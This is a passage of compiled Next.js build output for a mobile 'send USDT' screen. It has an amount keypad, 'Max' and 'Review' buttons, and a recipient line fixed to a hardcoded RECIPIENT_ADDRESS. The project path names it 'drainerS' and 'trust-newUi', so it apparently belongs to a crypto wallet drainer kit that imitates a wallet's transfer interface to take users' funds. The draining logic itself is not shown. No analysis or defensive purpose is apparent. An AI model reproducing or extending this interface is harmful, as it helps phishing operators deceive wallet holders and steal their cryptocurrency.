                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    className: "shrink-0 px-4 pt-7 pb-3",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                        onClick: ()=>{
                            setShowSuccess(false);
                            setAmount('');
                            setStatus('');
                        },
                        className: "w-full h-[54px] rounded-full bg-[#3d30ff] text-white text-[19px] font-bold cursor-pointer active:scale-[0.99] transition-all",
                        children: "Done"
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 304,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 303,
                    columnNumber: 9
                }, this)
            ]
        }, void 0, true, {
            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
            lineNumber: 250,
            columnNumber: 7
        }, this);
    }
    // ── Transfer Form ──
    const keypadButtons = [
        '1',
        '2',
        '3',
        '4',
        '5',
        '6',
        '7',
        '8',
        '9',
        '.',
        '0',
        'delete'
    ];
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
        className: "fixed inset-0 w-full h-full bg-[#fcfcfd] flex flex-col overflow-hidden font-sans text-[#101014]",
        children: [
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("header", {
                className: "relative h-[70px] shrink-0 border-b border-[#e8e8eb] flex items-center justify-center",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                        type: "button",
                        "aria-label": "Go back",
                        className: "absolute left-4 top-3 h-[44px] w-[44px] rounded-full border border-white bg-[#f5f5f6] flex items-center justify-center",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                            width: "23",
                            height: "23",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "3",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                d: "m15 18-6-6 6-6"
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 333,
                                columnNumber: 13
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 332,
                            columnNumber: 11
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 327,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("h1", {
                        className: "text-[20px] leading-none font-bold tracking-[-0.04em]",
                        children: "Amount"
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 336,
                        columnNumber: 9
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 326,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("section", {
                className: "min-h-[64px] shrink-0 px-[18px] py-3 border-b border-[#e8e8eb]",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                    className: "text-[16px] leading-[1.25] font-bold tracking-[-0.025em] break-all",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                            className: "text-[#90919c]",
                            children: "To: "
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 342,
                            columnNumber: 11
                        }, this),
                        RECIPIENT_ADDRESS
                    ]
                }, void 0, true, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 341,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 340,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("main", {
                className: "shrink-0 flex flex-col overflow-hidden px-4 pt-7",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                        type: "text",
                        readOnly: true,
                        placeholder: "0",
                        "aria-label": "USDT amount",
                        className: "w-[150px] sm:w-[180px] md:w-[200px] self-center bg-transparent text-center text-[40px] leading-none font-medium tracking-[-0.06em] text-[#101014] placeholder:text-[#d3d3da] outline-none",
                        value: amount
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 350,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                        className: "mt-2 flex items-center justify-center text-[18px] leading-none font-medium",
                        children: [
                            "≈ $",
                            usdValue,
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                className: "ml-1 inline-flex",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                    width: "21",
                                    height: "24",
                                    viewBox: "0 0 22 25",
                                    fill: "none",
                                    stroke: "currentColor",
                                    strokeWidth: "2.5",
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "M6 3v18M2.5 6.5 6 3l3.5 3.5"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 364,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "M16 22V4m-3.5 14.5L16 22l3.5-3.5"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 365,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 363,
                                    columnNumber: 13
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 362,
                                columnNumber: 11
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 360,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        className: "mt-8 flex items-center pb-4",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                className: "relative h-[42px] w-[42px] shrink-0 rounded-full bg-[#25a77d]",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("img", {
                                        src: "/tether-usdt.png",
                                        alt: "Tether USDT",
                                        className: "h-full w-full rounded-full object-cover"
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 373,
                                        columnNumber: 13
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                        className: "absolute -right-1 -bottom-0.5 h-[18px] w-[18px] rounded-[5px] bg-[#171719] border-2 border-[#fcfcfd] flex items-center justify-center overflow-hidden",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("img", {
                                            src: "/bnb.png",
                                            alt: "TRON Network",
                                            className: "h-full w-full object-cover"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 379,
                                            columnNumber: 15
                                        }, this)
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 378,
                                        columnNumber: 13
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 372,
                                columnNumber: 11
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                className: "ml-3.5",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                    className: "text-[18px] leading-none font-bold tracking-[-0.035em]",
                                    children: "Tether USDT"
                                }, void 0, false, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 387,
                                    columnNumber: 13
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 386,
                                columnNumber: 11
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                                type: "button",
                                onClick: handleMax,
                                className: "ml-auto h-[44px] min-w-[62px] rounded-full bg-[#eeeeF1] px-3.5 text-[18px] font-medium",
                                children: "Max"
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 389,
                                columnNumber: 11
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 371,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        className: "grid grid-cols-3 gap-y-6 px-5 pb-3",
                        children: keypadButtons.map((btn)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                                type: "button",
                                onClick: ()=>btn === 'delete' ? handleDelete() : handleDigitPress(btn),
                                "aria-label": btn === 'delete' ? 'Delete last digit' : undefined,
                                className: "h-[25px] text-[23px] leading-none font-medium tracking-[-0.04em] active:opacity-40 flex items-center justify-center",
                                children: btn === 'delete' ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                    width: "27",
                                    height: "22",
                                    viewBox: "0 0 48 40",
                                    fill: "none",
                                    stroke: "currentColor",
                                    strokeWidth: "4",
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "M17 5h21a6 6 0 0 1 6 6v18a6 6 0 0 1-6 6H17L4 20 17 5Z"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 410,
                                            columnNumber: 19
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "m22 14 10 12M32 14 22 26"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 411,
                                            columnNumber: 19
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 409,
                                    columnNumber: 17
                                }, this) : btn
                            }, btn, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 401,
                                columnNumber: 13
                            }, this))
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 399,
                        columnNumber: 9
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 348,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                className: "shrink-0 px-4 pt-7 pb-3",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                    disabled: !hasAmount || isProcessing,
                    onClick: handleReview,
                    className: `w-full h-[54px] rounded-full text-[19px] font-bold transition-all flex items-center justify-center gap-2 ${hasAmount && !isProcessing ? 'bg-[#3d30ff] text-white cursor-pointer active:scale-[0.99]' : 'bg-[#f0f0f2] text-[#d2d2d9] cursor-not-allowed'}`,
                    children: isProcessing ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["Fragment"], {
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                className: "animate-spin h-5 w-5",
                                viewBox: "0 0 24 24",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("circle", {
                                        className: "opacity-25",
                                        cx: "12",
                                        cy: "12",
                                        r: "10",
                                        stroke: "currentColor",
                                        strokeWidth: "4",
                                        fill: "none"
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 435,
                                        columnNumber: 17
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                        className: "opacity-75",
                                        fill: "currentColor",
                                        d: "M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 444,
                                        columnNumber: 17
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 434,
                                columnNumber: 15
                            }, this),
                            "Processing..."
                        ]
                    }, void 0, true) : 'Review'
                }, void 0, false, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 423,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 422,
                columnNumber: 7
            }, this)
        ]
    }, void 0, true, {
        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
        lineNumber: 324,
        columnNumber: 5
    }, this);
}
}),
